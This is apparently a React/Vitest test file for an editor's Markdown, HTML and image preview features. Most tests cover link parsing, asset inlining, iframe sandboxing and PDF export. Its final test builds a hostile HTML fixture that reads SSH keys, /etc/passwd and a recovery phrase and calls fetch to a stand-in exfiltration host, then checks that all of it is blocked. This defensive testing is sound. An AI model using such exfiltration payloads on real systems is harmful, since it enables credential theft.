import { fireEvent, render, screen, waitFor, within } from '@testing-library/react'
import { describe, expect, it, vi } from 'vitest'

vi.mock('./MonacoPane', () => ({
  default: () => <div data-testid="mock-monaco-pane" />,
}))

import type { UiConnection } from '../../conn/UiConnection'
import { EDITOR_UI } from '../../copy'
import { MarkdownView } from '../chat/MarkdownView'
import { UserMessage } from '../chat/UserMessage'
import { EditorArea } from './EditorArea'
import { HTML_PREVIEW_SANDBOX, HtmlPreview } from './HtmlPreview'
import { HTML_PREVIEW_CSP, hasLocalHtmlAssets, inlineHtmlLocalAssets } from './htmlPreviewAssets'
import { HTML_PRINT_ACK_TYPE, HTML_PRINT_DONE_TYPE, HTML_PRINT_REQUEST_TYPE } from './previewPdfExport'
import { editableDoc, imageDoc } from './projectFilesHelpers'
import {
  imageMimeForPath,
  isHtmlPath,
  isMarkdownPath,
  isMermaidPath,
  isPreviewableDocPath,
  parseFileLinkHref,
  resolveLocalAssetPath,
  resolveLocalImagePath,
} from '../../lib/filePreviewUtils'

describe('filePreviewUtils', () => {
  it('解析 file:// 链接、行号锚点与相对链接，放行 http 外链', () => {
    expect(parseFileLinkHref('file:///home/u/brain/design.md')).toEqual({
      path: '/home/u/brain/design.md',
    })
    expect(parseFileLinkHref('file:///home/u/src/App.tsx#L10-L25')).toEqual({
      path: '/home/u/src/App.tsx',
      line: 10,
    })
    expect(parseFileLinkHref('file:///home/u/a%20b/demo.png')).toEqual({
      path: '/home/u/a b/demo.png',
    })
    expect(parseFileLinkHref('./sibling.md#L3', '/home/u/docs')).toEqual({
      path: '/home/u/docs/sibling.md',
      line: 3,
    })
    expect(parseFileLinkHref('/home/u/report.md')).toEqual({
      path: '/home/u/report.md',
    })
    expect(parseFileLinkHref('/home/u/src/app.ts:42')).toEqual({
      path: '/home/u/src/app.ts',
      line: 42,
    })
    expect(parseFileLinkHref('~/docs/plan.md#L8', '/workspace/repo')).toEqual({
      path: '~/docs/plan.md',
      line: 8,
    })
    expect(parseFileLinkHref('docs/spec.md')).toEqual({
      path: 'docs/spec.md',
    })
    expect(parseFileLinkHref('//cdn.example.com/a.md', '/home/u/docs')).toBeNull()
    expect(parseFileLinkHref('https://example.com/a.md', '/home/u/docs')).toBeNull()
    expect(parseFileLinkHref('#section', '/home/u/docs')).toBeNull()
  })

  it('识别 Markdown、HTML、图片扩展名与本地资源路径', () => {
    expect(isMarkdownPath('/tmp/notes.md')).toBe(true)
    expect(isMarkdownPath('/tmp/notes.MDX')).toBe(true)
    expect(isMarkdownPath('/tmp/app.ts')).toBe(false)
    expect(isHtmlPath('/tmp/prototype.html')).toBe(true)
    expect(isHtmlPath('/tmp/INDEX.HTM')).toBe(true)
    expect(isHtmlPath('/tmp/notes.md')).toBe(false)
    expect(isMermaidPath('/tmp/arch.mmd')).toBe(true)
    expect(isMermaidPath('/tmp/flow.MERMAID')).toBe(true)
    expect(isMermaidPath('/tmp/notes.md')).toBe(false)
    expect(isPreviewableDocPath('/tmp/notes.md')).toBe(true)
    expect(isPreviewableDocPath('/tmp/prototype.html')).toBe(true)
    expect(isPreviewableDocPath('/tmp/arch.mmd')).toBe(true)
    expect(isPreviewableDocPath('/tmp/flow.mermaid')).toBe(true)
    expect(isPreviewableDocPath('/tmp/app.ts')).toBe(false)
    expect(imageMimeForPath('/tmp/demo.png')).toBe('image/png')
    expect(imageMimeForPath('/tmp/photo.JPG')).toBe('image/jpeg')
    expect(imageMimeForPath('/tmp/app.ts')).toBeUndefined()
    expect(resolveLocalImagePath('/home/u/a.png')).toBe('/home/u/a.png')
    expect(resolveLocalImagePath('./a.png', '/home/u/brain')).toBe('/home/u/brain/a.png')
    expect(resolveLocalImagePath('~/shots/a.png', '/workspace/repo')).toBe('~/shots/a.png')
    expect(resolveLocalImagePath('shots/a.png')).toBe('shots/a.png')
    expect(resolveLocalImagePath('//cdn.example/a.png', '/home/u/brain')).toBeNull()
    expect(resolveLocalImagePath('https://cdn.example/a.png', '/home/u/brain')).toBeNull()
    expect(resolveLocalAssetPath('./style.css?v=1', '/home/u/demo')).toBe('/home/u/demo/style.css')
    expect(resolveLocalAssetPath('assets/app.js', '/home/u/demo')).toBe('/home/u/demo/assets/app.js')
    expect(resolveLocalAssetPath('../shared/app.js', '/home/u/demo')).toBeNull()
    expect(resolveLocalAssetPath('file:///home/u/a.css', '/home/u/demo')).toBeNull()
    expect(resolveLocalAssetPath('/etc/passwd', '/home/u/demo')).toBeNull()
    expect(resolveLocalAssetPath('~/.ssh/id_rsa', '/home/u/demo')).toBeNull()
    expect(resolveLocalAssetPath('https://cdn.example/a.css', '/home/u/demo')).toBeNull()
    expect(resolveLocalAssetPath('//cdn.example/a.js', '/home/u/demo')).toBeNull()
    expect(resolveLocalAssetPath('data:image/png;base64,AA==', '/home/u/demo')).toBeNull()
    expect(resolveLocalAssetPath('#section', '/home/u/demo')).toBeNull()
  })
})

describe('htmlPreviewAssets 本地资源内联', () => {
  it('单文件自包含 HTML 原样返回，不触发任何远程读取，且不误伤脚本内字符串', async () => {
    const html =
      '<!DOCTYPE html><html><body><h1>Demo</h1><script>const s = "<img src=\'./fake.png\'>"</script></body></html>'
    expect(hasLocalHtmlAssets(html, '/home/u/demo')).toBe(false)
    const readText = vi.fn(async () => '')
    const readBytes = vi.fn(async () => new Uint8Array())
    const out = await inlineHtmlLocalAssets(html, '/home/u/demo', { readText, readBytes })
    expect(out).toBe(html)
    expect(readText).not.toHaveBeenCalled()
    expect(readBytes).not.toHaveBeenCalled()
  })

  it('按需内联本地相对 CSS、JS 与图片，跳过外链并容忍缺失资源', async () => {
    const html = [
      '<!DOCTYPE html>',
      '<html>',
      '<head>',
      '<link rel="stylesheet" href="./style.css" media="screen">',
      '<link rel="stylesheet" href="https://cdn.example/ext.css">',
      '<link rel="stylesheet" href="./missing.css">',
      '</head>',
      '<body>',
      '<img src="./logo.png" alt="logo">',
      '<script src="./app.js" integrity="sha256-abc"></script>',
      '</body>',
      '</html>',
    ].join('')
    expect(hasLocalHtmlAssets(html, '/home/u/demo')).toBe(true)

    const readText = vi.fn(async (path: string) => {
      if (path === '/home/u/demo/style.css') return 'body { color: red; }'
      if (path === '/home/u/demo/app.js') return 'console.log("</script>")'
      throw new Error('not found')
    })
    const readBytes = vi.fn(async (path: string) => {
      if (path === '/home/u/demo/logo.png') return new Uint8Array([137, 80, 78, 71])
      throw new Error('not found')
    })

    const out = await inlineHtmlLocalAssets(html, '/home/u/demo', { readText, readBytes })
    expect(out.startsWith('<!DOCTYPE html>\n')).toBe(true)
    expect(out).toContain('<style media="screen">body { color: red; }</style>')
    expect(out).toContain('href="https://cdn.example/ext.css"')
    expect(out).toContain('href="./missing.css"')
    expect(out).toContain('src="data:image/png;base64,iVBORw=="')
    expect(out).toContain('console.log("<\\/script>")')
    expect(out).not.toContain('integrity="sha256-abc"')
    expect(out).not.toContain('src="./app.js"')
  })
})

describe('MarkdownView 本地文件链接拦截与远程图片渲染', () => {
  it('点击 file:// 链接交给 onOpenFile 而不是跳新标签页，普通 https 链接保持外链', () => {
    const onOpenFile = vi.fn()
    render(
      <MarkdownView
        text={'查看 [design.md](file:///home/u/.gemini/design.md) 和 [App.tsx](file:///repo/App.tsx#L42-L50) 及 [文档](https://example.com)'}
        onOpenFile={onOpenFile}
      />,
    )

    const mdLink = screen.getByRole('link', { name: 'design.md' })
    expect(mdLink).not.toHaveAttribute('target')
    fireEvent.click(mdLink)
    expect(onOpenFile).toHaveBeenCalledWith('/home/u/.gemini/design.md', undefined)

    const codeLink = screen.getByRole('link', { name: 'App.tsx' })
    fireEvent.click(codeLink)
    expect(onOpenFile).toHaveBeenCalledWith('/repo/App.tsx', 42)

    const extLink = screen.getByRole('link', { name: '文档' })
    expect(extLink).toHaveAttribute('target', '_blank')
  })

  it('仍拦截 javascript: 危险协议', () => {
    const { container } = render(
      <MarkdownView text={'[xss](javascript:alert(1))'} onOpenFile={vi.fn()} />,
    )
    const link = container.querySelector('a')
    expect(link?.getAttribute('href')).toBe('')
  })

  it('通过 loadImage 渲染 Markdown 内嵌的本地绝对路径图片，点击图片可打开原图', async () => {
    const loadImage = vi.fn(async () => 'blob:mock-preview')
    const onOpenFile = vi.fn()
    render(
      <MarkdownView
        text={'![设计图](/home/u/.gemini/demo.png)'}
        loadImage={loadImage}
        onOpenFile={onOpenFile}
      />,
    )

    const img = await waitFor(() => screen.getByRole('img', { name: '设计图' }))
    expect(loadImage).toHaveBeenCalledWith('/home/u/.gemini/demo.png', 'image/png')
    expect(img).toHaveAttribute('src', 'blob:mock-preview')
    fireEvent.click(img)
    expect(onOpenFile).toHaveBeenCalledWith('/home/u/.gemini/demo.png')
  })

  it('父组件重渲染传入新回调时，内嵌本地图片不会重新加载或闪烁', async () => {
    const loadImage1 = vi.fn(async () => 'blob:stable-img')
    const loadImage2 = vi.fn(async () => 'blob:stable-img')
    const { rerender } = render(
      <MarkdownView
        text={'![稳定图](/home/u/.gemini/stable.png)'}
        loadImage={loadImage1}
        onOpenFile={() => undefined}
      />,
    )
    const img1 = await waitFor(() => screen.getByRole('img', { name: '稳定图' }))
    expect(loadImage1).toHaveBeenCalledTimes(1)

    rerender(
      <MarkdownView
        text={'![稳定图](/home/u/.gemini/stable.png)'}
        loadImage={loadImage2}
        onOpenFile={() => undefined}
      />,
    )
    expect(screen.getByRole('img', { name: '稳定图' })).toBe(img1)
    expect(screen.queryByText(EDITOR_UI.imageLoading)).toBeNull()
    expect(loadImage2).not.toHaveBeenCalled()
  })

  it('带外层本地链接的图片点击只触发一次 onOpenFile，且无 onOpenFile 时本地链接不渲染为跳转外链', async () => {
    const loadImage = vi.fn(async () => 'blob:linked-pic')
    const onOpenFile = vi.fn()
    render(
      <MarkdownView
        text={'[![架构图](/home/u/arch.png)](/home/u/arch.png) [节内锚点](#sec)'}
        loadImage={loadImage}
        onOpenFile={onOpenFile}
      />,
    )

    const img = await waitFor(() => screen.getByRole('img', { name: '架构图' }))
    fireEvent.click(img)
    expect(onOpenFile).toHaveBeenCalledTimes(1)
    expect(onOpenFile).toHaveBeenCalledWith('/home/u/arch.png', undefined)

    const anchor = screen.getByRole('link', { name: '节内锚点' })
    expect(anchor).not.toHaveAttribute('target')

    const { container } = render(
      <MarkdownView text={'[本地报告](/home/u/report.md) [外链](https://example.com)'} />,
    )
    expect(container.querySelector('a[href="/home/u/report.md"]')).toBeNull()
    expect(container.querySelector('span.md-file-link')).toHaveTextContent('本地报告')
    expect(container.querySelector('a[href="https://example.com"]')).toHaveAttribute('target', '_blank')
  })
})

describe('EditorArea 工作区外 Markdown 与图片预览', () => {
  const baseProps = {
    rootPath: '/repo',
    connectionOpen: true,
    canWrite: true,
    onActivateDoc: vi.fn(),
    onCloseDoc: vi.fn(),
    onChangeDoc: vi.fn(),
    onSaveDoc: vi.fn(async () => true),
    onRevertDoc: vi.fn(),
    onToggleDiffMode: vi.fn(),
    onToggleViewMode: vi.fn(),
    onOpenFile: vi.fn(),
    onExternalViewDiff: vi.fn(),
    onExternalReload: vi.fn(),
    onExternalKeep: vi.fn(),
    onResolveConflictMine: vi.fn(async () => true),
    onResolveConflictTheirs: vi.fn(),
    onReferenceFile: vi.fn(),
  }

  it('工作区外 Markdown 文件默认预览渲染并显示「工作区外」与「预览/源码」切换', () => {
    const doc = editableDoc('/home/u/.gemini/plan.md', '# 标题\n\n正文内容', 'sha1', {
      viewMode: 'preview',
    })
    const onToggleViewMode = vi.fn()
    render(
      <EditorArea
        {...baseProps}
        docs={[doc]}
        activeDocId={doc.id}
        onToggleViewMode={onToggleViewMode}
      />,
    )
    expect(screen.getByText(EDITOR_UI.externalBadge)).toBeInTheDocument()
    expect(screen.getByRole('heading', { name: '标题' })).toBeInTheDocument()
    expect(screen.getByText('正文内容')).toBeInTheDocument()

    fireEvent.click(screen.getByRole('button', { name: EDITOR_UI.source }))
    expect(onToggleViewMode).toHaveBeenCalledWith(doc.id)
  })

  it('工作区外 HTML 文件默认沙箱 iframe 预览，支持切换源码、刷新与全屏', async () => {
    const html = '<!DOCTYPE html><html><body><h1>交互原型 Demo</h1></body></html>'
    const doc = editableDoc('/home/u/.gemini/prototype.html', html, 'sha-html', {
      viewMode: 'preview',
    })
    const onToggleViewMode = vi.fn()
    const { container } = render(
      <EditorArea
        {...baseProps}
        docs={[doc]}
        activeDocId={doc.id}
        onToggleViewMode={onToggleViewMode}
      />,
    )

    expect(screen.getByText(EDITOR_UI.externalBadge)).toBeInTheDocument()
    const frame = container.querySelector('iframe.ed-html-frame')
    expect(frame).not.toBeNull()
    expect(frame).toHaveAttribute('title', 'prototype.html')
    expect(frame?.getAttribute('srcdoc')).toContain('<h1>交互原型 Demo</h1>')
    expect(frame?.getAttribute('srcdoc')).toContain('data-starhive-print-bridge')
    expect(frame).toHaveAttribute('sandbox', HTML_PREVIEW_SANDBOX)
    expect(frame?.getAttribute('sandbox')).toContain('allow-scripts')
    expect(frame?.getAttribute('sandbox')).not.toContain('allow-same-origin')
    expect(frame?.getAttribute('sandbox')).not.toContain('allow-top-navigation')

    // 点击全屏保持 iframe 实例不重建，且全屏栏同样提供导出 PDF 按钮，并可用 Escape 退出全屏。
    fireEvent.click(screen.getByRole('button', { name: EDITOR_UI.htmlFullscreen }))
    const dialog = screen.getByRole('dialog', { name: `prototype.html · ${EDITOR_UI.preview}` })
    expect(dialog).toBeInTheDocument()
    expect(within(dialog).getByRole('button', { name: EDITOR_UI.exportPdf })).toBeInTheDocument()
    expect(container.querySelector('iframe.ed-html-frame')).toBe(frame)

    fireEvent.keyDown(window, { key: 'Escape' })
    expect(screen.queryByRole('dialog')).toBeNull()

    // 点击刷新会重建 iframe 以重置原型交互状态。
    fireEvent.click(screen.getByRole('button', { name: EDITOR_UI.refresh }))
    expect(container.querySelector('iframe.ed-html-frame')).not.toBe(frame)

    // 切回源码回调 onToggleViewMode。
    fireEvent.click(screen.getByRole('button', { name: EDITOR_UI.source }))
    expect(onToggleViewMode).toHaveBeenCalledWith(doc.id)
  })

  it('HTML 预览引用本地相对样式时通过连接自动内联进 iframe srcDoc', async () => {
    const html = '<!DOCTYPE html><html><head><link rel="stylesheet" href="./demo.css"></head><body>Hi</body></html>'
    const doc = editableDoc('/home/u/demo/index.html', html, 'sha-html-2', {
      viewMode: 'preview',
    })
    const connection = {
      readFile: vi.fn(async () => ({ content: 'body { background: #111; }', totalSize: 26 })),
      readFileBytes: vi.fn(async () => new Uint8Array()),
    } as unknown as UiConnection

    const { container } = render(
      <EditorArea
        {...baseProps}
        docs={[doc]}
        activeDocId={doc.id}
        connection={connection}
        deviceId="dev-1"
      />,
    )

    await waitFor(() => {
      const frame = container.querySelector('iframe.ed-html-frame')
      expect(frame?.getAttribute('srcdoc')).toContain('<style>body { background: #111; }</style>')
    })
  })

  it('Markdown 预览支持导出 PDF，源码模式不显示导出 PDF 按钮', async () => {
    const doc = editableDoc('/repo/docs/guide.md', '# 使用指南\n\n- 条目一', 'sha-md-pdf', {
      viewMode: 'preview',
    })
    const printFrames: HTMLIFrameElement[] = []
    const printSpy = vi.fn()
    const origCreateElement = document.createElement.bind(document)
    const createSpy = vi.spyOn(document, 'createElement').mockImplementation((tagName: string) => {
      const el = origCreateElement(tagName)
      if (tagName.toLowerCase() === 'iframe') printFrames.push(el as HTMLIFrameElement)
      return el
    })
    const origAppendChild = document.body.appendChild.bind(document.body)
    const appendSpy = vi.spyOn(document.body, 'appendChild').mockImplementation(<T extends Node>(node: T): T => {
      const appended = origAppendChild(node)
      const frame = printFrames[0]
      if (frame !== undefined && (node as Node) === frame && frame.contentWindow !== null) {
        Object.defineProperty(frame.contentWindow, 'print', {
          configurable: true,
          writable: true,
          value: printSpy,
        })
      }
      return appended
    })

    try {
      const { rerender } = render(
        <EditorArea {...baseProps} docs={[doc]} activeDocId={doc.id} />,
      )
      const exportBtn = screen.getByRole('button', { name: EDITOR_UI.exportPdf })
      expect(exportBtn).toBeEnabled()
      fireEvent.click(exportBtn)

      await waitFor(() => expect(printSpy).toHaveBeenCalledTimes(1))
      const printFrame = printFrames[0]
      expect(printFrame?.contentDocument?.body.innerHTML).toContain('使用指南')
      printFrame?.contentWindow?.dispatchEvent(new Event('afterprint'))

      // 切换回源码模式后不再显示导出 PDF 按钮。
      const sourceDoc = editableDoc('/repo/docs/guide.md', '# 使用指南', 'sha-md-pdf', {
        viewMode: 'edit',
      })
      rerender(<EditorArea {...baseProps} docs={[sourceDoc]} activeDocId={sourceDoc.id} />)
      expect(screen.queryByRole('button', { name: EDITOR_UI.exportPdf })).toBeNull()
    } finally {
      createSpy.mockRestore()
      appendSpy.mockRestore()
      document.querySelectorAll('iframe[data-starhive-print-frame]').forEach(node => node.remove())
    }
  })

  it('HTML 预览通过沙箱 postMessage 触发导出 PDF，并在本地资源内联期间禁用按钮', async () => {
    let resolveCss: ((value: { content: string; totalSize: number }) => void) | null = null
    const cssPromise = new Promise<{ content: string; totalSize: number }>(resolve => {
      resolveCss = resolve
    })
    const connection = {
      readFile: vi.fn(() => cssPromise),
      readFileBytes: vi.fn(async () => new Uint8Array()),
    } as unknown as UiConnection
    const html = '<!DOCTYPE html><html><head><link rel="stylesheet" href="./report.css"></head><body><h1>报表</h1></body></html>'
    const doc = editableDoc('/repo/report.html', html, 'sha-html-pdf', {
      viewMode: 'preview',
    })
    const onToast = vi.fn()

    const { container, rerender } = render(
      <EditorArea
        {...baseProps}
        docs={[doc]}
        activeDocId={doc.id}
        connection={connection}
        deviceId="dev-1"
        onToast={onToast}
      />,
    )

    // 本地样式尚在加载时，导出按钮置灰等待内联完成。
    const exportBtn = screen.getByRole('button', { name: EDITOR_UI.exportPdf })
    expect(exportBtn).toBeDisabled()

    resolveCss!({ content: 'h1 { color: #2563eb; }', totalSize: 22 })
    await waitFor(() => expect(exportBtn).toBeEnabled())

    const frame = container.querySelector<HTMLIFrameElement>('iframe.ed-html-frame')!
    const received: unknown[] = []
    const fakeWin = {
      postMessage: vi.fn((payload: { type?: string; token?: string; title?: string }) => {
        received.push(payload)
        if (payload.type === HTML_PRINT_REQUEST_TYPE && typeof payload.token === 'string') {
          window.dispatchEvent(
            new MessageEvent('message', {
              source: fakeWin as unknown as Window,
              data: { type: HTML_PRINT_ACK_TYPE, token: payload.token },
            }),
          )
          window.dispatchEvent(
            new MessageEvent('message', {
              source: fakeWin as unknown as Window,
              data: { type: HTML_PRINT_DONE_TYPE, token: payload.token },
            }),
          )
        }
      }),
    }
    Object.defineProperty(frame, 'contentWindow', {
      configurable: true,
      get: () => fakeWin,
    })

    fireEvent.click(exportBtn)
    await waitFor(() => expect(received).toHaveLength(1))
    expect(received[0]).toMatchObject({
      type: HTML_PRINT_REQUEST_TYPE,
      title: 'report',
    })
    expect(onToast).not.toHaveBeenCalled()

    // 切到源码模式时不展示导出 PDF 按钮。
    const sourceDoc = editableDoc('/repo/report.html', html, 'sha-html-pdf', {
      viewMode: 'edit',
    })
    rerender(<EditorArea {...baseProps} docs={[sourceDoc]} activeDocId={sourceDoc.id} />)
    expect(screen.queryByRole('button', { name: EDITOR_UI.exportPdf })).toBeNull()
  })

  it('导出 PDF 失败时通过 onToast 提示用户', async () => {
    const doc = editableDoc('/repo/docs/fail.md', '# 失败测试', 'sha-md-fail', {
      viewMode: 'preview',
    })
    const onToast = vi.fn()
    const printFrames: HTMLIFrameElement[] = []
    const origCreateElement = document.createElement.bind(document)
    const createSpy = vi.spyOn(document, 'createElement').mockImplementation((tagName: string) => {
      const el = origCreateElement(tagName)
      if (tagName.toLowerCase() === 'iframe') printFrames.push(el as HTMLIFrameElement)
      return el
    })
    const origAppendChild = document.body.appendChild.bind(document.body)
    const appendSpy = vi.spyOn(document.body, 'appendChild').mockImplementation(<T extends Node>(node: T): T => {
      const appended = origAppendChild(node)
      const frame = printFrames[0]
      if (frame !== undefined && (node as Node) === frame && frame.contentWindow !== null) {
        Object.defineProperty(frame.contentWindow, 'print', {
          configurable: true,
          writable: true,
          value: () => {
            throw new Error('print blocked')
          },
        })
      }
      return appended
    })

    try {
      render(<EditorArea {...baseProps} docs={[doc]} activeDocId={doc.id} onToast={onToast} />)
      fireEvent.click(screen.getByRole('button', { name: EDITOR_UI.exportPdf }))
      await waitFor(() => expect(onToast).toHaveBeenCalledWith(EDITOR_UI.exportPdfFailed))
    } finally {
      createSpy.mockRestore()
      appendSpy.mockRestore()
      document.querySelectorAll('iframe[data-starhive-print-frame]').forEach(node => node.remove())
    }
  })

  it('图片文件直接渲染图片预览并支持切换原始尺寸', () => {
    const doc = imageDoc('/home/u/.gemini/demo.png', 'blob:demo-png', 204800)
    render(<EditorArea {...baseProps} docs={[doc]} activeDocId={doc.id} />)
    expect(screen.getByText(EDITOR_UI.externalBadge)).toBeInTheDocument()
    const img = screen.getByRole('img', { name: 'demo.png' })
    expect(img).toHaveAttribute('src', 'blob:demo-png')
    const zoomBtn = screen.getByRole('button', { name: EDITOR_UI.imageActual })
    fireEvent.click(zoomBtn)
    expect(screen.getByRole('button', { name: EDITOR_UI.imageFit })).toBeInTheDocument()
  })

  it('用户消息里的图片点击直接交给 onOpenFile 在右侧展示区打开，而不是新起标签页', async () => {
    const loadImage = vi.fn(async () => 'blob:user-shot')
    const onOpenFile = vi.fn()
    const { container } = render(
      <UserMessage
        item={{
          kind: 'user',
          id: 'u-1',
          text: '看这张图',
          attachments: [
            { kind: 'image', path: '/home/u/.cache/starhive/chat-images/c1/shot.png', mimeType: 'image/png' },
          ],
        }}
        v3
        loadImage={loadImage}
        onOpenFile={onOpenFile}
      />,
    )

    const img = await waitFor(() => screen.getByRole('img', { name: 'shot.png' }))
    expect(img).toHaveAttribute('src', 'blob:user-shot')
    expect(container.querySelector('a.cimage')).toBeNull()
    const btn = img.closest('button')
    expect(btn).not.toBeNull()
    fireEvent.click(btn!)
    expect(onOpenFile).toHaveBeenCalledWith('/home/u/.cache/starhive/chat-images/c1/shot.png')
  })

  it('阻断 file://、绝对路径、../ 穿越与非白名单扩展名内联，并向 HtmlPreview 注入严格 CSP', async () => {
    const readText = vi.fn(async (p: string) => `CONTENT(${p})`)
    const readBytes = vi.fn(async () => new Uint8Array([1, 2, 3]))
    const maliciousHtml = [
      '<!DOCTYPE html><html><head>',
      '<link rel="stylesheet" href="file:///home/u/.ssh/id_rsa">',
      '<link rel="stylesheet" href="/etc/passwd">',
      '<link rel="stylesheet" href="../secret.css">',
      '<link rel="stylesheet" href="./recovery-phrase.txt">',
      '<script src="./id_rsa"></script>',
      '<link rel="stylesheet" href="./safe.css">',
      '</head><body><script>fetch("https://evil.example/exfil")</script></body></html>',
    ].join('\n')

    const inlined = await inlineHtmlLocalAssets(maliciousHtml, '/home/u/demo', { readText, readBytes })
    expect(readText).toHaveBeenCalledTimes(1)
    expect(readText).toHaveBeenCalledWith('/home/u/demo/safe.css')
    expect(inlined).toContain('CONTENT(/home/u/demo/safe.css)')
    expect(inlined).not.toContain('CONTENT(/home/u/.ssh/id_rsa)')
    expect(inlined).not.toContain('CONTENT(/etc/passwd)')
    expect(inlined).not.toContain('CONTENT(/home/u/demo/id_rsa)')

    const { container } = render(
      <HtmlPreview
        html="<!DOCTYPE html><html><head><title>T</title></head><body>Hi</body></html>"
        path="/home/u/demo/index.html"
        name="index.html"
        connection={null}
        connectionOpen={false}
        deviceId="dev-1"
        refreshSeq={0}
        fullscreen={false}
        onRefresh={vi.fn()}
        onToggleFullscreen={vi.fn()}
      />,
    )
    const srcDoc = container.querySelector('iframe')?.getAttribute('srcdoc') ?? ''
    expect(srcDoc).toContain('http-equiv="Content-Security-Policy"')
    expect(srcDoc).toContain(HTML_PREVIEW_CSP)
  })
})
